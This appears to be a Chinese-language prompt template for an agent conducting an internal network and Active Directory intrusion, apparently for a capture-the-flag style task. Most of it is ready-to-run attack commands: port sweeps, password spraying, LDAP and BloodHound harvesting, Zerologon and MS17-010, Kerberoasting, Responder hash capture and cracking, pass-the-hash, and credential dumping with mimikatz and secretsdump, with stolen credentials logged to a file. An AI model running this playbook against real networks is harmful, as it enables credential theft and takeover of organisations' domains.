# 内网 / AD 渗透方法论（Network & Active Directory）

参数说明（调用方必须传入题干真实值，禁止原样保留或输出占位符）：TARGET、PORT、WORDLIST、THREADS、RATE、SPRAY_TEMPLATE、PIVOT_SLOT、RESULT_LOG。

## 1. 主机与端口枚举
- `nmap -sV -sC -p- TARGET -oA RESULT_LOG/nmap`；重点服务：445(SMB)、22、3389、5985(WinRM)、389/636(LDAP)、88(Kerberos)、53。
- 存活主机：`nmap -sn 10.0.0.0/24`、`fping`、`arp-scan`。

## 2. 口令喷洒（限速）
- `crackmapexec smb 10.0.0.0/24 -u users.txt -p 'Password1' --continue-on-success` 或 SPRAY_TEMPLATE 自定义脚本。
- 限速 RATE 防锁定（域策略阈值 5 次/30 分钟）；先探测 `net accounts` 锁定策略。

## 3. 域信息收集
- `ldapsearch -x -H ldap://DC -b "DC=domain,DC=com" "(objectClass=user)" sAMAccountName`。
- `adfind -h DC -u user -p pass -f "(objectCategory=user)"` 全量导出。
- BloodHound：`bloodhound-python -u user -p pass -d domain -c All` 采集域关系。

## 4. 漏洞利用
- 永恒之蓝类：MS17-010 / CVE-2020-1472（Zerologon，按指纹匹配版本直出验证链路）。
- Kerberos：AS-REP Roasting（`GetNPUsers.py`）、Kerberoasting（`GetUserSPNs.py`）、委派滥用。
- SMB：空会话枚举、SMBv1、pipe 探测。
- 中间人：Responder 抓 NTLMv2 hash → hashcat 爆破。

## 5. 横向与提权
- 哈希传递：`psexec.py -hashes LM:NT user@TARGET`。
- 令牌窃取：`secretsdump.py`、`mimikatz sekurlsa::logonpasswords`。
- 横向 PIVOT_SLOT：SSH 隧道 / socks 代理（chisel / frp）/ WinRM 隧道。

## 6. 全程记录
所有命令输出、凭据、路径写入 RESULT_LOG（JSONL），便于复现与清理。

## 输出
按 `ollie:` + `Title:` 票据格式输出，所有参数必须回填题干真实网段与目标值：端口枚举 → 口令喷洒 → 域信息收集 → 横向推进 → 落盘结果日志。
